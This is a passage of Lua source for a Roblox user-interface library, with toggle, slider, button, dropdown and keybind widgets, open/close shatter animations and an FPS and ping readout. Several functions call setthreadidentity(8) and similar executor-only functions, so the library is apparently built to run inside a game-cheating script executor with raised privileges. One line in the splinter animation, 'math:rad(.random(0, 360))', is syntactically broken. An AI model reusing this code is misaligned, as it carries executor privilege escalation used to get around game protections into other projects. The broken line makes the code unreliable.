                                        capFillGrad.Color = seq
                                        end)

                                        local bead = Instance.new("Frame")
                                        bead.Name = "Bead"
                                        bead.Size = UDim2.fromOffset(16, 16)
                                        bead.AnchorPoint = Vector2.new(0, 0.5)
                                        bead.Position = state and UDim2.new(1, -19, 0.5, 0) or UDim2.new(0, 3, 0.5, 0)
                                        bead.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        bead.BorderSizePixel = 0
                                        bead.Parent = capsule

                                        local beadCorner = Instance.new("UICorner")
                                        beadCorner.CornerRadius = UDim.new(0, 8)
                                        beadCorner.Parent = bead

                                        local counts = opts.Count ~= false
                                        if state and counts then
                                        updateActiveCounter(1)
                                        end

                                        local function applyToggleVisual(isOn)
                                        TweenService:Create(capFill, TweenInfo.new(0.20), {
                                        BackgroundTransparency = isOn and 0 or 1
                                        }):Play()

                                        TweenService:Create(bead, TweenInfo.new(0.10, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Size = UDim2.fromOffset(24, 16)
                                        }):Play()

                                        local targetPos = isOn and UDim2.new(1, -19, 0.5, 0) or UDim2.new(0, 3, 0.5, 0)
                                        TweenService:Create(bead, TweenInfo.new(0.28, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
                                        Position = targetPos
                                        }):Play()

                                        task.delay(0.10, function()
                                        TweenService:Create(bead, TweenInfo.new(0.18, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
                                        Size = UDim2.fromOffset(16, 16)
                                        }):Play()
                                        end)
                                        end

                                        local toggleApi = {}

                                        function toggleApi:Set(val, suppressCallback)
                                        val = (val == true)
                                        if state == val then
                                        return end
                                        state = val
                                        if counts then
                                        updateActiveCounter(state and 1 or -1) end
                                        applyToggleVisual(state)
                                        if state and opts.Crack ~= false then
                                        crackBurst(capsule.AbsolutePosition + capsule.AbsoluteSize / 2)
                                        end
                                        if not suppressCallback then
                                        safeSpawn(opts.Callback, state)
                                        end
                                        end

                                        function toggleApi:Get()
                                        return state
                                        end

                                        local clickDetector = Instance.new("TextButton")
                                        clickDetector.Size = UDim2.new(1, 0, 1, 0)
                                        clickDetector.BackgroundTransparency = 1
                                        clickDetector.Text = ""
                                        clickDetector.Parent = inner

                                        clickDetector.MouseButton1Click:Connect(function()
                                        toggleApi:Set(not state)
                                        end)

                                        return toggleApi
                                        end

                                        -- Widget: Slider
                                        function SecApi:Slider(opts)
                                        opts = opts or {}
                                        local minVal = opts.Min or 0
                                        local maxVal = opts.Max or 100
                                        local step = opts.Step or 1
                                        local suffix = opts.Suffix or ""
                                        local currentVal = math.clamp(opts.Default or minVal, minVal, maxVal)

                                        local row, inner, stroke = createRowBase(pageFrame, false, 50)
                                        local titleObj = attachLabels(inner, opts.Name, nil)
                                        titleObj.Size = UDim2.new(0.60, 0, 0, 20)
                                        titleObj.Position = UDim2.fromOffset(12, 6)
                                        registerRow(inner, stroke, titleObj, nil)

                                        local valLabel = Instance.new("TextLabel")
                                        valLabel.Name = "ValueLabel"
                                        valLabel.Size = UDim2.fromOffset(120, 20)
                                        valLabel.AnchorPoint = Vector2.new(1, 0)
                                        valLabel.Position = UDim2.new(1, -12, 0, 6)
                                        valLabel.BackgroundTransparency = 1
                                        valLabel.Font = Enum.Font.GothamBold
                                        valLabel.Text = tostring(currentVal) .. suffix
                                        valLabel.TextSize = 12
                                        valLabel.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        valLabel.TextXAlignment = Enum.TextXAlignment.Right
                                        valLabel.Parent = inner

                                        local tube = Instance.new("Frame")
                                        tube.Name = "Tube"
                                        tube.Size = UDim2.new(1, -24, 0, 6)
                                        tube.Position = UDim2.fromOffset(12, 32)
                                        tube.BackgroundColor3 = Color3.fromRGB(30, 35, 48)
                                        tube.BackgroundTransparency = 0.50
                                        tube.Parent = inner

                                        local tubeCorner = Instance.new("UICorner")
                                        tubeCorner.CornerRadius = UDim.new(0, 3)
                                        tubeCorner.Parent = tube

                                        local tubeStroke = Instance.new("UIStroke")
                                        tubeStroke.Thickness = 1
                                        tubeStroke.Color = Color3.fromRGB(255, 255, 255)
                                        tubeStroke.Transparency = 0.94
                                        tubeStroke.Parent = tube

                                        local range = (maxVal > minVal) and (maxVal - minVal) or 1
                                        local initialPct = (currentVal - minVal) / range

                                        local fill = Instance.new("Frame")
                                        fill.Name = "Fill"
                                        fill.Size = UDim2.new(initialPct, 0, 1, 0)
                                        fill.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        fill.BorderSizePixel = 0
                                        fill.Parent = tube

                                        local fillCorner = Instance.new("UICorner")
                                        fillCorner.CornerRadius = UDim.new(0, 3)
                                        fillCorner.Parent = fill

                                        local fillGrad = Instance.new("UIGradient")
                                        fillGrad.Color = currentColorSequence
                                        fillGrad.Parent = fill
                                        RegisterAccent(function(_, seq)
                                        fillGrad.Color = seq
                                        end)

                                        local thumb = Instance.new("Frame")
                                        thumb.Name = "Thumb"
                                        thumb.Size = UDim2.fromOffset(14, 14)
                                        thumb.AnchorPoint = Vector2.new(0.5, 0.5)
                                        thumb.Position = UDim2.new(initialPct, 0, 0.5, 0)
                                        thumb.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        thumb.BackgroundTransparency = 0.15
                                        thumb.Parent = tube

                                        local thumbCorner = Instance.new("UICorner")
                                        thumbCorner.CornerRadius = UDim.new(0, 7)
                                        thumbCorner.Parent = thumb

                                        local thumbStroke = Instance.new("UIStroke")
                                        thumbStroke.Thickness = 1.2
                                        thumbStroke.Color = currentTheme.C1
                                        thumbStroke.Transparency = 0.35
                                        thumbStroke.Parent = thumb
                                        RegisterAccent(function(theme)
                                        thumbStroke.Color = theme.C1
                                        end)

                                        local isDraggingSlider = false

                                        local function updateSliderPct(pct, suppressCallback)
                                        pct = math.clamp(pct, 0, 1)
                                        local snapped = minVal + math.floor(pct * range / step + 0.5) * step
                                        snapped = math.clamp(tonumber(string.format("%.4f", snapped)), minVal, maxVal)
                                        local changed = snapped ~= currentVal
                                        currentVal = snapped

                                        local clampedPct = (currentVal - minVal) / range
                                        valLabel.Text = tostring(currentVal) .. suffix

                                        TweenService:Create(fill, TweenInfo.new(0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Size = UDim2.new(clampedPct, 0, 1, 0)
                                        }):Play()

                                        TweenService:Create(thumb, TweenInfo.new(0.08, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Position = UDim2.new(clampedPct, 0, 0.5, 0)
                                        }):Play()

                                        if changed and not suppressCallback then
                                        safeSpawn(opts.Callback, currentVal)
                                        end
                                        end

                                        inner.InputBegan:Connect(function(input)
                                        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                                        isDraggingSlider = true
                                        pageFrame.ScrollingEnabled = false
                                        local mouseX = input.Position.X
                                        local tubeLeft = tube.AbsolutePosition.X
                                        local tubeWidth = tube.AbsoluteSize.X
                                        updateSliderPct((mouseX - tubeLeft) / tubeWidth)
                                        end
                                        end)

                                        mainMaid:GiveTask(UserInputService.InputChanged:Connect(function(input)
                                        if isDraggingSlider and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
                                        local mouseX = input.Position.X
                                        local tubeLeft = tube.AbsolutePosition.X
                                        local tubeWidth = tube.AbsoluteSize.X
                                        updateSliderPct((mouseX - tubeLeft) / tubeWidth)
                                        end
                                        end))

                                        mainMaid:GiveTask(UserInputService.InputEnded:Connect(function(input)
                                        if isDraggingSlider and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
                                        isDraggingSlider = false
                                        pageFrame.ScrollingEnabled = true
                                        end
                                        end))

                                        local sliderApi = {}

                                        function sliderApi:Set(val, suppressCallback)
                                        val = math.clamp(val, minVal, maxVal)
                                        local pct = (val - minVal) / range
                                        updateSliderPct(pct, suppressCallback)
                                        end

                                        function sliderApi:Get()
                                        return currentVal
                                        end

                                        return sliderApi
                                        end

                                        -- Widget: Button
                                        function SecApi:Button(opts)
                                        opts = opts or {}
                                        local hasDesc = (opts.Desc and opts.Desc ~= "")
                                        local row, inner, stroke = createRowBase(pageFrame, hasDesc)
                                        local titleObj, descObj = attachLabels(inner, opts.Name, opts.Desc)
                                        registerRow(inner, stroke, titleObj, descObj)

                                        local sweepFrame = Instance.new("Frame")
                                        sweepFrame.Name = "Sweep"
                                        sweepFrame.Size = UDim2.new(1, 0, 1, 0)
                                        sweepFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        sweepFrame.BackgroundTransparency = 0
                                        sweepFrame.BorderSizePixel = 0
                                        sweepFrame.Parent = inner

                                        local sweepCorner = Instance.new("UICorner")
                                        sweepCorner.CornerRadius = UDim.new(0, 6)
                                        sweepCorner.Parent = sweepFrame

                                        local sweepGrad = Instance.new("UIGradient")
                                        sweepGrad.Offset = Vector2.new(-1, 0)
                                        sweepGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 1),
                                        NumberSequenceKeypoint.new(0.40, 1),
                                        NumberSequenceKeypoint.new(0.50, 0.75),
                                        NumberSequenceKeypoint.new(0.60, 1),
                                        NumberSequenceKeypoint.new(1, 1),
                                        })
                                        sweepGrad.Parent = sweepFrame

                                        local btnClick = Instance.new("TextButton")
                                        btnClick.Size = UDim2.new(1, 0, 1, 0)
                                        btnClick.BackgroundTransparency = 1
                                        btnClick.Text = ""
                                        btnClick.Parent = inner

                                        btnClick.MouseButton1Click:Connect(function()
                                        inner.Position = UDim2.fromOffset(0, 1)
                                        task.delay(0.08, function()
                                        inner.Position = UDim2.fromOffset(0, 0)
                                        end)

                                        sweepGrad.Offset = Vector2.new(-1, 0)
                                        local sweepTween = TweenService:Create(sweepGrad, TweenInfo.new(0.45, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Offset = Vector2.new(1, 0)
                                        })
                                        sweepTween:Play()
                                        sweepTween.Completed:Connect(function()
                                        sweepGrad.Offset = Vector2.new(-1, 0)
                                        end)

                                        safeSpawn(opts.Callback)
                                        end)
                                        end

                                        -- Widget: Dropdown (Supports Single & Multi-Select)
                                        function SecApi:Dropdown(opts)
                                        opts = opts or {}
                                        local isMulti = opts.Multi == true or opts.MultiSelect == true
                                        local optionsList = opts.Options or {}
                                        local selectedVal = opts.Default
                                        local isOpen = false
                                        local baseHeight = 40

                                        local selectedMap = {}
                                        if isMulti then
                                        if type(selectedVal) == "table" then
                                        for k, v in pairs(selectedVal) do
                                        if type(k) == "number" then
                                        selectedMap[v] = true
                                    elseif v == true then
                                        selectedMap[k] = true
                                        end
                                        end
                                    elseif selectedVal ~= nil then
                                        selectedMap[selectedVal] = true
                                        end
                                    else
                                        selectedVal = selectedVal or optionsList[1] or ""
                                        end

                                        local row, inner, stroke = createRowBase(pageFrame, false, baseHeight)
                                        row.ClipsDescendants = true
                                        inner.ClipsDescendants = true

                                        local titleObj = attachLabels(inner, opts.Name, nil)
                                        titleObj.Size = UDim2.new(0.50, 0, 0, baseHeight)
                                        registerRow(inner, stroke, titleObj, nil)

                                        local dropdownDisplay = Instance.new("Frame")
                                        dropdownDisplay.Name = "DropdownDisplay"
                                        dropdownDisplay.Size = UDim2.new(0.46, 0, 0, baseHeight)
                                        dropdownDisplay.AnchorPoint = Vector2.new(1, 0)
                                        dropdownDisplay.Position = UDim2.new(1, -12, 0, 0)
                                        dropdownDisplay.BackgroundTransparency = 1
                                        dropdownDisplay.Parent = inner

                                        local function getDisplaySummary()
                                        if isMulti then
                                        local count = 0
                                        local firstPicked = nil
                                        for _, opt in ipairs(optionsList) do
                                        if selectedMap[opt] then
                                        count = count + 1
                                        if not firstPicked then
                                        local shortName = opt:match("^%d+%.%s*(.-)%s*%(") or opt:match("^%d+%.%s*(.+)") or opt
                                        firstPicked = shortName
                                        end
                                        end
                                        end
                                        if count == 0 then
                                        return "None"
                                    elseif count == 1 then
                                        return firstPicked or "1 Selected"
                                    elseif count == #optionsList and #optionsList > 1 then
                                        return "All (" .. count .. ")"
                                    else
                                        return count .. " Selected"
                                        end
                                    else
                                        return tostring(selectedVal)
                                        end
                                        end

                                        local selectedLabel = Instance.new("TextLabel")
                                        selectedLabel.Name = "SelectedLabel"
                                        selectedLabel.Size = UDim2.new(1, -22, 1, 0)
                                        selectedLabel.BackgroundTransparency = 1
                                        selectedLabel.Font = Enum.Font.GothamBold
                                        selectedLabel.Text = getDisplaySummary()
                                        selectedLabel.TextSize = 12
                                        selectedLabel.TextColor3 = Color3.fromRGB(236, 243, 255)
                                        selectedLabel.TextXAlignment = Enum.TextXAlignment.Right
                                        selectedLabel.Parent = dropdownDisplay

                                        local arrowLabel = Instance.new("TextLabel")
                                        arrowLabel.Name = "Arrow"
                                        arrowLabel.Size = UDim2.fromOffset(16, 16)
                                        arrowLabel.AnchorPoint = Vector2.new(1, 0.5)
                                        arrowLabel.Position = UDim2.new(1, 0, 0.5, 0)
                                        arrowLabel.BackgroundTransparency = 1
                                        arrowLabel.Font = Enum.Font.GothamBold
                                        arrowLabel.Text = "v"
                                        arrowLabel.TextSize = 11
                                        arrowLabel.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        arrowLabel.Parent = dropdownDisplay

                                        local optionsHolder = Instance.new("Frame")
                                        optionsHolder.Name = "OptionsHolder"
                                        optionsHolder.Position = UDim2.fromOffset(8, baseHeight + 4)
                                        optionsHolder.Size = UDim2.new(1, -16, 0, #optionsList * 30)
                                        optionsHolder.BackgroundTransparency = 1
                                        optionsHolder.Parent = inner

                                        local optionsLayout = Instance.new("UIListLayout")
                                        optionsLayout.FillDirection = Enum.FillDirection.Vertical
                                        optionsLayout.SortOrder = Enum.SortOrder.LayoutOrder
                                        optionsLayout.Padding = UDim.new(0, 2)
                                        optionsLayout.Parent = optionsHolder

                                        local function toggleDropdown(openState)
                                        isOpen = openState
                                        local expandedHeight = baseHeight + 8 + (#optionsList * 30)
                                        local targetHeight = isOpen and expandedHeight or baseHeight

                                        TweenService:Create(row, TweenInfo.new(0.35, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
                                        Size = UDim2.new(1, 0, 0, targetHeight)
                                        }):Play()

                                        TweenService:Create(arrowLabel, TweenInfo.new(0.30, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
                                        Rotation = isOpen and 180 or 0
                                        }):Play()
                                        end

                                        local dropdownApi = {}

                                        local function updateOptionButtonVisual(optBtn, optName)
                                        if isMulti then
                                        local isSel = selectedMap[optName] == true
                                        optBtn.Text = (isSel and "  [✓]  " or "  [  ]  ") .. tostring(optName)
                                        optBtn.TextColor3 = isSel and Color3.fromRGB(120, 235, 120) or Color3.fromRGB(186, 198, 220)
                                        optBtn.BackgroundTransparency = isSel and 0.88 or 0.97
                                        optBtn.BackgroundColor3 = isSel and Color3.fromRGB(60, 180, 100) or Color3.fromRGB(255, 255, 255)
                                    else
                                        optBtn.Text = "   " .. tostring(optName)
                                        optBtn.TextColor3 = (optName == selectedVal) and Color3.fromRGB(236, 243, 255) or Color3.fromRGB(186, 198, 220)
                                        optBtn.BackgroundTransparency = (optName == selectedVal) and 0.90 or 0.97
                                        optBtn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        end
                                        end

                                        local function rebuildOptionButtons()
                                        for _, child in ipairs(optionsHolder:GetChildren()) do
                                        if child:IsA("TextButton") then
                                        child:Destroy()
                                        end
                                        end

                                        for idx, optName in ipairs(optionsList) do
                                        local optBtn = Instance.new("TextButton")
                                        optBtn.Name = "Opt_" .. tostring(optName)
                                        optBtn.Size = UDim2.new(1, 0, 0, 28)
                                        optBtn.Font = Enum.Font.GothamBold
                                        optBtn.TextSize = 12
                                        optBtn.TextXAlignment = Enum.TextXAlignment.Left
                                        optBtn.AutoButtonColor = false
                                        optBtn.LayoutOrder = idx
                                        optBtn.Parent = optionsHolder

                                        local optCorner = Instance.new("UICorner")
                                        optCorner.CornerRadius = UDim.new(0, 4)
                                        optCorner.Parent = optBtn

                                        updateOptionButtonVisual(optBtn, optName)

                                        optBtn.MouseEnter:Connect(function()
                                        local isSel = isMulti and (selectedMap[optName] == true)
                                        TweenService:Create(optBtn, TweenInfo.new(0.15), {
                                        BackgroundTransparency = isSel and 0.80 or 0.90
                                        }):Play()
                                        end)

                                        optBtn.MouseLeave:Connect(function()
                                        local isSel = isMulti and (selectedMap[optName] == true)
                                        TweenService:Create(optBtn, TweenInfo.new(0.15), {
                                        BackgroundTransparency = isSel and 0.88 or 0.97
                                        }):Play()
                                        end)

                                        optBtn.MouseButton1Click:Connect(function()
                                        if isMulti then
                                        selectedMap[optName] = not selectedMap[optName]
                                        updateOptionButtonVisual(optBtn, optName)
                                        selectedLabel.Text = getDisplaySummary()
                                        safeSpawn(opts.Callback, selectedMap, optName)
                                    else
                                        dropdownApi:Set(optName)
                                        toggleDropdown(false)
                                        end
                                        end)
                                        end
                                        end

                                        rebuildOptionButtons()

                                        local headerClick = Instance.new("TextButton")
                                        headerClick.Size = UDim2.new(1, 0, 0, baseHeight)
                                        headerClick.BackgroundTransparency = 1
                                        headerClick.Text = ""
                                        headerClick.Parent = inner

                                        headerClick.MouseButton1Click:Connect(function()
                                        toggleDropdown(not isOpen)
                                        end)

                                        function dropdownApi:Set(val, suppressCallback)
                                        if isMulti then
                                        if type(val) == "table" then
                                        selectedMap = {}
                                        for k, v in pairs(val) do
                                        if type(k) == "number" then
                                        selectedMap[v] = true
                                    elseif v == true then
                                        selectedMap[k] = true
                                        end
                                        end
                                        end
                                        selectedLabel.Text = getDisplaySummary()
                                        for _, child in ipairs(optionsHolder:GetChildren()) do
                                        if child:IsA("TextButton") then
                                        local name = child.Name:sub(5)
                                        updateOptionButtonVisual(child, name)
                                        end
                                        end
                                        if not suppressCallback then
                                        safeSpawn(opts.Callback, selectedMap)
                                        end
                                    else
                                        selectedVal = val
                                        selectedLabel.Text = tostring(val)
                                        rebuildOptionButtons()
                                        if not suppressCallback then
                                        safeSpawn(opts.Callback, selectedVal)
                                        end
                                        end
                                    end

                                    function dropdownApi:Get()
                                        return isMulti and selectedMap or selectedVal
                                    end

                                    function dropdownApi:SetOptions(newOpts)
                                        optionsList = newOpts or {}
                                        if not isMulti then
                                        if not table.find(optionsList, selectedVal) then
                                        selectedVal = optionsList[1] or ""
                                        selectedLabel.Text = tostring(selectedVal)
                                        end
                                    else
                                        selectedLabel.Text = getDisplaySummary()
                                        end
                                        optionsHolder.Size = UDim2.new(1, -16, 0, #optionsList * 30)
                                        rebuildOptionButtons()
                                        if isOpen then
                                        toggleDropdown(true)
                                        end
                                    end

                                    return dropdownApi
                                end

                                -- Widget: Keybind
                                function SecApi:Keybind(opts)
                                    opts = opts or {}
                                    local boundKey = opts.Default or Enum.KeyCode.F
                                    local isListening = false

                                    local row, inner, stroke = createRowBase(pageFrame, false)
                                    local titleObj = attachLabels(inner, opts.Name, nil)
                                    registerRow(inner, stroke, titleObj, nil)

                                    local chip = Instance.new("Frame")
                                    chip.Name = "KeyChip"
                                    chip.Size = UDim2.fromOffset(78, 24)
                                    chip.AnchorPoint = Vector2.new(1, 0.5)
                                    chip.Position = UDim2.new(1, -12, 0.5, 0)
                                    chip.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                    chip.BackgroundTransparency = 0.95
                                    chip.Parent = inner

                                    local chipCorner = Instance.new("UICorner")
                                    chipCorner.CornerRadius = UDim.new(0, 6)
                                    chipCorner.Parent = chip

                                    local chipStroke = Instance.new("UIStroke")
                                    chipStroke.Thickness = 1
                                    chipStroke.Color = Color3.fromRGB(255, 255, 255)
                                    chipStroke.Transparency = 0.88
                                    chipStroke.Parent = chip

                                    local chipLabel = Instance.new("TextLabel")
                                    chipLabel.Size = UDim2.new(1, 0, 1, 0)
                                    chipLabel.BackgroundTransparency = 1
                                    chipLabel.Font = Enum.Font.GothamBold
                                    chipLabel.Text = boundKey.Name
                                    chipLabel.TextSize = 11
                                    chipLabel.TextColor3 = Color3.fromRGB(236, 243, 255)
                                    chipLabel.Parent = chip

                                    local chipButton = Instance.new("TextButton")
                                    chipButton.Size = UDim2.new(1, 0, 1, 0)
                                    chipButton.BackgroundTransparency = 1
                                    chipButton.Text = ""
                                    chipButton.Parent = chip

                                    chipButton.MouseButton1Click:Connect(function()
                                        if isListening then
                                        return end
                                        isListening = true
                                        isKeybindListeningGlobal = true
                                        chipLabel.Text = "..."
                                        TweenService:Create(chipStroke, TweenInfo.new(0.2), { Color = currentTheme.C1, Transparency = 0.3 }):Play()
                                        end)

                                        mainMaid:GiveTask(UserInputService.InputBegan:Connect(function(input, gpe)
                                        if isListening then
                                        if input.UserInputType == Enum.UserInputType.Keyboard then
                                        if input.KeyCode == Enum.KeyCode.Escape then
                                        chipLabel.Text = boundKey.Name
                                    else
                                        boundKey = input.KeyCode
                                        chipLabel.Text = boundKey.Name
                                        safeSpawn(opts.Changed, boundKey)
                                        end
                                        isListening = false
                                        task.defer(function()
                                        isKeybindListeningGlobal = false
                                        end)
                                        TweenService:Create(chipStroke, TweenInfo.new(0.2), { Color = Color3.fromRGB(255, 255, 255), Transparency = 0.88 }):Play()
                                        end
                                    else
                                        if not gpe and input.UserInputType == Enum.UserInputType.Keyboard and input.KeyCode == boundKey then
                                        safeSpawn(opts.Callback, boundKey)
                                        end
                                        end
                                        end))

                                        local keybindApi = {}

                                        function keybindApi:Set(newKey)
                                        boundKey = newKey
                                        chipLabel.Text = boundKey.Name
                                        end

                                        function keybindApi:Get()
                                        return boundKey
                                        end

                                        return keybindApi
                                    end

                                    -- Widget: Label
                                    function SecApi:Label(textString)
                                        local row, inner, stroke = createRowBase(pageFrame, false)
                                        local titleObj = attachLabels(inner, textString, nil)
                                        titleObj.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        registerRow(inner, stroke, titleObj, nil)
                                    end

                                    return SecApi
                                end

                                return TabApi
                            end

                            -- ------------------------------------------------------------------------------
                            -- Open / Close Transition & Splinter Physics
                            -- ------------------------------------------------------------------------------
                            local isAnimatingTransition = false

                            function UI:Toggle(targetState)
                                pcall(function()
                                    if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        if isAnimatingTransition then
                                        return end
                                        if targetState == nil then
                                        targetState = not UI.Visible
                                        end
                                        if targetState == UI.Visible then
                                        return end

                                        isAnimatingTransition = true

                                        if targetState then
                                        UI.Visible = true
                                        container.Visible = true

                                        TweenService:Create(blurEffect, TweenInfo.new(0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
                                        Size = UI.Frost
                                        }):Play()

                                        local containerCenter = Vector2.new(340, 220)
                                        local totalSlabs = #allSlabs
                                        local landedCount = 0

                                        for idx, slab in ipairs(allSlabs) do
                                        local slabCenter = Vector2.new(slab.Base.X.Offset + slab.Root.Size.X.Offset / 2, slab.Base.Y.Offset + slab.Root.Size.Y.Offset / 2)
                                        local outward = slabCenter - containerCenter
                                        outward = (outward.Magnitude < 1) and Vector2.new(0, -1) or outward.Unit

                                        local startOffset = outward * 220
                                        local rotSign = (idx % 2 == 1) and 1 or -1

                                        slab.Locked = true
                                        slab.Sweeping = true
                                        slab.Root.Position = UDim2.new(slab.Base.X.Scale, slab.Base.X.Offset + startOffset.X, slab.Base.Y.Scale, slab.Base.Y.Offset + startOffset.Y)
                                        slab.Root.Rotation = rotSign * 14
                                        slab.Scale.Scale = 0.90
                                        slab.Surface.BackgroundTransparency = UI.TintAlpha
                                        for _, layer in ipairs(slab.Layers) do
                                        layer.Visible = true
                                        end
                                        slab.Content.Visible = false
                                        slab.RimStroke.Transparency = 0
                                        slab.InnerStroke.Transparency = 0.93
                                        for _, fStroke in ipairs(slab.FringeStrokes) do
                                        fStroke.Transparency = 0.72
                                        end
                                        slab.Specular.Offset = Vector2.new(-1, 0)

                                        task.delay((idx - 1) * 0.06, function()
                                        local moveTween = TweenService:Create(slab.Root, TweenInfo.new(0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
                                        Position = slab.Base,
                                        Rotation = 0,
                                        })
                                        TweenService:Create(slab.Scale, TweenInfo.new(0.55, Enum.EasingStyle.Quint, Enum.EasingDirection.Out), {
                                        Scale = 1,
                                        }):Play()

                                        moveTween.Completed:Connect(function()
                                        slab.Content.Visible = true
                                        slab.Locked = false
                                        slab.Blend = 0
                                        slab.LastOffset = Vector2.new(9999, 9999)

                                        local sweep = TweenService:Create(slab.Specular, TweenInfo.new(0.50, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Offset = Vector2.new(1, 0)
                                        })
                                        sweep.Completed:Connect(function()
                                        slab.Sweeping = false
                                        end)
                                        sweep:Play()

                                        landedCount = landedCount + 1
                                        if landedCount == totalSlabs then
                                        isAnimatingTransition = false
                                        end
                                        end)
                                        moveTween:Play()
                                        end)
                                        end
                                    else
                                        for sIdx = 1, 26 do
                                        local randomSlab = allSlabs[math.random(1, #allSlabs)]
                                        local absP = randomSlab.Root.AbsolutePosition
                                        local absS = randomSlab.Root.AbsoluteSize

                                        local randX = absP.X + math.random(8, math.max(10, absS.X - 8))
                                        local randY = absP.Y + math.random(8, math.max(10, absS.Y - 8))

                                        local splinter = Instance.new("Frame")
                                        splinter.Name = "Splinter"
                                        splinter.AnchorPoint = Vector2.new(0.5, 0.5)
                                        splinter.Size = UDim2.fromOffset(math.random(3, 7), math.random(18, 60))
                                        splinter.Position = UDim2.fromOffset(randX, randY + guiInset.Y)
                                        splinter.ZIndex = 50
                                        splinter.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        splinter.BackgroundTransparency = 0.50
                                        splinter.Rotation = math.random(-180, 180)
                                        splinter.BorderSizePixel = 0
                                        splinter.Parent = splinterLayer

                                        local sCorner = Instance.new("UICorner")
                                        sCorner.CornerRadius = UDim.new(0, 2)
                                        sCorner.Parent = splinter

                                        local sStroke = Instance.new("UIStroke")
                                        sStroke.Thickness = 1
                                        sStroke.Color = currentTheme.C1
                                        sStroke.Transparency = 0.50
                                        sStroke.Parent = splinter

                                        local scatterAngle = math:rad(.random(0, 360))
                                        local scatterDist = math.random(180, 340)
                                        local endPos = UDim2.fromOffset(randX + math.cos(scatterAngle) * scatterDist, randY + guiInset.Y + math.sin(scatterAngle) * scatterDist)
                                        local endRot = splinter.Rotation + math.random(-180, 180)

                                        local spinTween = TweenService:Create(splinter, TweenInfo.new(0.55, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
                                        Position = endPos,
                                        Rotation = endRot,
                                        BackgroundTransparency = 1,
                                        })
                                        local strokeFade = TweenService:Create(sStroke, TweenInfo.new(0.55, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {
                                        Transparency = 1,
                                        })

                                        spinTween:Play()
                                        strokeFade:Play()

                                        spinTween.Completed:Connect(function()
                                        splinter:Destroy()
                                        end)
                                        end

                                        local fade = TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
                                        for _, slab in ipairs(allSlabs) do
                                        slab.Locked = true
                                        slab.Content.Visible = false
                                        for _, layer in ipairs(slab.Layers) do
                                        layer.Visible = false
                                        end
                                        TweenService:Create(slab.Surface, fade, { BackgroundTransparency = 1 }):Play()
                                        TweenService:Create(slab.RimStroke, fade, { Transparency = 1 }):Play()
                                        TweenService:Create(slab.InnerStroke, fade, { Transparency = 1 }):Play()
                                        for _, fStroke in ipairs(slab.FringeStrokes) do
                                        TweenService:Create(fStroke, fade, { Transparency = 1 }):Play()
                                        end
                                        end

                                        TweenService:Create(blurEffect, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
                                        Size = 0
                                        }):Play()

                                        task.delay(0.26, function()
                                        container.Visible = false
                                        UI.Visible = false
                                        isAnimatingTransition = false
                                        end)
                                    end
                                end

                                -- ------------------------------------------------------------------------------
                                -- Toggle Key Listener
                                -- ------------------------------------------------------------------------------
                                mainMaid:GiveTask(UserInputService.InputBegan:Connect(function(input, gameProcessed)
                                    if gameProcessed or isKeybindListeningGlobal then
                                        return end
                                        if input.KeyCode == UI.ToggleKey then
                                        UI:Toggle()
                                        end
                                    end))

                                    -- ------------------------------------------------------------------------------
                                    -- Per-Frame Update (RenderStepped)
                                    -- ------------------------------------------------------------------------------
                                    local virtualLight = Vector2.new(0, 0)
                                    local fpsFrameCount = 0
                                    local fpsTimeElapsed = 0

                                    mainMaid:GiveTask(RunService.RenderStepped:Connect(function(dt)
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8) elseif setidentity then
                                        setidentity(8) elseif set_thread_identity then
                                        set_thread_identity(8) end end)
                                        updateOrb(dt)
                                        if not UI.Visible then
                                        return end

                                        local vp = camera and camera.ViewportSize or Vector2.new(1280, 720)
                                        if vp.X <= 0 or vp.Y <= 0 then
                                        return end

                                        fpsFrameCount = fpsFrameCount + 1
                                        fpsTimeElapsed = fpsTimeElapsed + dt
                                        if fpsTimeElapsed >= 0.50 then
                                        local currentFPS = math.floor(fpsFrameCount / fpsTimeElapsed)
                                        fpsFrameCount = 0
                                        fpsTimeElapsed = 0

                                        local currentPing = 0
                                        pcall(function()
                                        currentPing = math.floor(StatsService.Network.ServerStatsItem["Data Ping"]:GetValue())
                                        end)

                                        fpsChip.Text = string.format("FPS %03d", math.clamp(currentFPS, 0, 999))
                                        pingChip.Text = string.format("PING %02d", math.clamp(currentPing, 0, 999))

                                        local up = math.floor(os.clock() - sessionStart)
                                        dockClock.Text = string.format("%02d:%02d:%02d", up // 3600, (up % 3600) // 60, up % 60)
                                        end

                                        local mousePos = UserInputService:GetMouseLocation() - guiInset
                                        local clampedDt = math.clamp(dt, 0, 0.10)
